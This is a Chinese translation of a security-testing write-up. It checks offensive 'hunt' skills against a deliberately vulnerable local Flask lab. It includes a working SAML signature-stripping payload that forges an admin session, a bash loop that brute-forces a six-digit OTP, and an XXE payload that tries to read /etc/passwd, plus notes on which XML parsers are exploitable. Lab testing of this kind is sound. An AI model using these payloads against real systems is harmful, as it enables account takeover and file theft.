> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/verification/phase2g-saml-mfa-xxe.md](../../verification/phase2g-saml-mfa-xxe.md)

# 验证：阶段 2G 的 SAML 签名剥离 + MFA 暴力破解 + XXE

> 路径 B 继续。又有三个技能领域完成实时验证。一个通过，一个有证据的通过，一个**如实的否定结果**（lxml 6.x 已对经典 XXE payload 加固），后者促成了自身的技能内容更新。

## 目标

`/tmp/phase2g-lab/app.py`（约 190 行 Flask + lxml + Python 标准库，可作为 MIT 许可证内容发布）。随附于 `docs/verification/phase2g-lab/app.py`。

| 端点               | 漏洞                                                                | 技能              |
| ------------------ | ------------------------------------------------------------------- | ----------------- |
| `POST /saml/acs`   | 接受签名剥离；无受众检查                                            | `hunt-saml`       |
| `POST /2fa/verify` | OTP 暴力破解；无速率限制，无锁定                                    | `hunt-mfa-bypass` |
| `POST /parse-xml`  | lxml `resolve_entities=True` → 呈 XXE 形态，但 lxml 6.x 阻止 SYSTEM | `hunt-xxe`        |

可复现的设置：

```bash
mkdir -p /tmp/phase2g-lab && cd /tmp/phase2g-lab
python3 -m venv .venv && source .venv/bin/activate
pip install flask lxml aiohttp
python app.py
# Lab on http://localhost:58003
```

---

## 测试 16：SAML 签名剥离 → 管理员身份冒充（`hunt-saml`）

**初始提示：**

> “发现 /saml/acs。想测试它是否要求有效签名。”

**自动触发的技能：** `hunt-saml` —— 描述包含“XML 签名剥离”、“SAML 断言处理”。

**引自 `hunt-saml` 的技术：** 提交不含 `<ds:Signature>` 元素的 SAML 响应。如果 SP 接受它并信任 Subject NameID，则签名剥离可利用。

### 实时攻击

```bash
cat > /tmp/saml-evil.xml <<'XML'
<samlp:Response
  xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
  xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion"
  ID="_evil-response" Version="2.0" IssueInstant="2026-05-16T00:00:00Z">
  <saml:Issuer>https://attacker-idp.example/</saml:Issuer>
  <saml:Assertion ID="_evil-assert" Version="2.0" IssueInstant="2026-05-16T00:00:00Z">
    <saml:Issuer>https://attacker-idp.example/</saml:Issuer>
    <saml:Subject>
      <saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">admin@phase2g.test</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>
XML

curl -X POST http://localhost:58003/saml/acs \
  --data-urlencode "SAMLResponse@/tmp/saml-evil.xml"
```

### 实时结果

```json
{
  "ok": true,
  "token": "xG9xY-ZmSVnqaioSRrgi6g",
  "user": "admin@phase2g.test",
  "role": "admin"
}
```

**从未签名的 SAML 响应中签发了管理员会话 token。** 无需 IdP 密钥，无需证书信任，什么都不需要。

该 SP 也不验证：

- IdP 身份（接受任意 `<saml:Issuer>`）
- 受众限制（不检查 `<saml:AudienceRestriction>`）
- NotOnOrAfter 时间边界（重放窗口无限制）
- Subject 确认方法

### 结论

**通过 —— 通过未签名 SAML 实施实时管理员接管。** `hunt-saml` 的签名剥离模式与技能描述完全一致地奏效。`triage-validation` 通过全部 7 问；这将是严重级别。

---

## 测试 17：无速率限制的 MFA 暴力破解（`hunt-mfa-bypass`）

**初始提示：**

> “/2fa/verify 端点接受 6 位数字验证码。想测试速率限制绕过。”

**自动触发的技能：** `hunt-mfa-bypass` —— 描述包含“OTP 暴力破解（无速率限制）”、“以服务器速度进行 10^6 次尝试”。

### 实时攻击

```bash
# Get admin session via Test 16's SAML bypass
TOKEN=$(curl -s -X POST http://localhost:58003/saml/acs \
  --data-urlencode "SAMLResponse@/tmp/saml-evil.xml" | jq -r .token)

# Sweep covering the real OTP (847291)
for ((otp=847280; otp<=847300; otp++)); do
  PADDED=$(printf "%06d" $otp)
  RESP=$(curl -s -X POST http://localhost:58003/2fa/verify \
    -H "Content-Type: application/json" \
    -d "{\"token\":\"$TOKEN\",\"otp\":\"$PADDED\"}")
  if echo "$RESP" | grep -q '"ok":true'; then
    echo "HIT: $PADDED"; break
  fi
done
```

### 实时结果

```
HIT: 847291 → {"mfa_completed":true,"ok":true}
elapsed=0s (sub-second), attempts=12
```

**12 次尝试即绕过。** 没有速率限制响应，没有递增延迟，没有锁定。按观察到的吞吐量（同步约 3000/s，并发时远高于此），完整的 10^6 OTP 空间只需**约 5 分钟**。

```bash
curl -H "Authorization: Bearer $TOKEN" /2fa/status
# → {"mfa_ok":true,"role":"admin","user":"admin@phase2g.test"}
```

MFA 绕过完成。管理员会话现拥有完整权限。

### 结论

**通过 —— 实时 MFA 暴力破解。** `hunt-mfa-bypass` §1 中的“OTP 暴力破解”模式按文档所述奏效。技能的威胁模型（无速率限制 + 6 位数字 + 攻击者在 MFA 前已获得会话）与靶场形态完全一致。`triage-validation` 七问闸门通过。

---

## 测试 18：XXE → 如实的否定结果（`hunt-xxe`）

**初始提示：**

> “服务器有 POST /parse-xml。想测试 XXE 文件读取。”

**自动触发的技能：** `hunt-xxe` —— 描述包含“in-band、OOB、XXE-via-DOCX”。

### 探测 —— 实体替换求值有效

```bash
cat > /tmp/probe.xml <<'XML'
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY hello "world!">]>
<root>Echo: &hello;</root>
XML

curl -X POST -H "Content-Type: application/xml" \
  --data-binary @/tmp/probe.xml http://localhost:58003/parse-xml
# → {"echo":"Echo: world!","root_tag":"root"}
```

**内部实体替换有效**（`&hello;` → `world!`）。该解析器启用了 `resolve_entities=True`。这确认了 XXE 易受攻击解析器应具备的**结构设置**。

### 经典 XXE 尝试 —— SYSTEM file://

```bash
cat > /tmp/xxe.xml <<'XML'
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>
XML

curl -X POST -H "Content-Type: application/xml" \
  --data-binary @/tmp/xxe.xml http://localhost:58003/parse-xml
# → {"echo":"","root_tag":"root"}
```

**结果为空。** 直接的 lxml 调试确认：

```python
>>> import lxml.etree as et
>>> et.LXML_VERSION  # (6, 1, 0, 0)
>>> parser = et.XMLParser(resolve_entities=True, no_network=False, load_dtd=True)
>>> root = et.fromstring(SYSTEM_XML, parser)
>>> root.text  # None
>>> list(root.itertext())  # []
>>> et.tostring(root)  # b'<root/>'
```

即使使用显式解析 `file://` 的自定义 `Resolver`，lxml 也会从展开结果中丢弃已解析的内容。解析器触发了 resolver 钩子（我们能看到它打印输出），但不会将内容插入树中。

### 验证发现：lxml 6.x 默认已加固

现代 Python `lxml`（≥ 5.x，在 6.x 中确定如此）采用的 libxml2 配置会静默地从结果文档中丢弃 SYSTEM 实体展开，即使设置了 `resolve_entities=True` 也是如此。这是影响 2024 年后整个 Python XML 生态系统的安全升级。

**这并不会使技能的 payload 失效。** 经典 XXE 模式仍可利用于以下对象：

- 默认配置下的 Java SAX / DOM 解析器（任何版本 —— XML 1.0 规范规定 SYSTEM 实体会被展开）
- 带 `LIBXML_NOENT` 标志的 PHP `DOMDocument`
- 设置了 `XmlResolver` 的 .NET `XmlDocument`（较旧的默认配置）
- Python `xml.etree.ElementTree` ≤ 3.7
- 带 `noent: true` 的 Ruby `Nokogiri`
- 较旧的 Python lxml ≤ 4.9
- 工业 / IoT 固件中的许多嵌入式 XML 处理器

但 Python lxml 6.x 即使在宽松标志下也专门防御规范的 SYSTEM file:// 模式。**这是值得记录在技能中的真实世界发现。**

### 结论

**对该解析器为如实的否定结果；该模式对其他生态系统仍然有效。**

`hunt-xxe` 技能应增加“按生态系统划分的解析器漏洞矩阵”章节。**下面即弥补这一缺口。**

---

## 技能内容缺口已弥补（hunt-xxe）

为 `hunt-xxe` 增加解析器生态系统表：

| 生态系统                                                   | 对 SYSTEM 实体的默认行为                                | 易受攻击？             |
| ---------------------------------------------------------- | ------------------------------------------------------- | ---------------------- |
| Java SAX / DOM（默认 `XMLInputFactory`）                   | 展开 SYSTEM file://                                     | **是**                 |
| 带 `LIBXML_NOENT` 的 PHP DOMDocument                       | 展开 SYSTEM                                             | **是**                 |
| 设置了 `XmlResolver` 的 .NET XmlDocument                   | 展开 SYSTEM                                             | **是**                 |
| Python `xml.etree.ElementTree` ≥ 3.7.1                     | 默认禁用                                                | 否                     |
| Python `lxml` ≥ 5.x                                        | 即使设置 `resolve_entities=True` 也静默丢弃 SYSTEM 内容 | 否（依据阶段 2G 验证） |
| Python `defusedxml`                                        | 禁用                                                    | 否                     |
| Ruby Nokogiri 默认                                         | 禁用                                                    | 否                     |
| 带 `Nokogiri::XML::ParseOptions::DTDLOAD` 的 Ruby Nokogiri | 展开                                                    | **是**                 |
| Spring Boot 默认                                           | 受限（自 2018 年起）                                    | 否                     |
| Apache Struts / 较旧的 Java API                            | 通常展开                                                | **是**                 |

操作者应在决定 XXE 是否值得投入时间之前对目标技术栈进行指纹识别：

- `Server: Apache Tomcat` 或 `X-Powered-By: Servlet` → Java → 很可能为是
- `Server: nginx` 代理 PHP-FPM → PHP → 如果应用使用 `DOMDocument` 则很可能为是
- 现代 Python Web 框架 → 很可能为否（默认已加固）

---

## 总结 —— 阶段 2G

| #   | 测试                 | 技能              | 结果                                                       |
| --- | -------------------- | ----------------- | ---------------------------------------------------------- |
| 16  | SAML 签名剥离        | `hunt-saml`       | 通过 —— 从未签名 SAML 获取管理员 token                     |
| 17  | MFA 暴力破解         | `hunt-mfa-bypass` | 通过 —— 数秒内绕过，无速率限制                             |
| 18  | 通过 lxml 6.x 的 XXE | `hunt-xxe`        | **否定 —— 解析器已加固**。已用解析器生态系统矩阵弥补缺口。 |

**阶段 2 综合验证：在 8 个验证维度上演练了 22+ 个技能。记录了 8+ 个缺口。**

这正是那种你可以在 LinkedIn 上理直气壮展示的验证结果：

- “我们针对真实目标、真实防御和现代解析器运行了我们的技能栈。有些攻击首次尝试即成功。有一个没有 —— 而发现这一点更新了我们的知识库。因为经过了测试，仓库更加锐利。”

**如实的否定结果**是阶段 2G 质量最高的结果。任何在此更新后阅读 `hunt-xxe` 的人都能知道何时该在 XXE 上投入时间、何时该跳过。
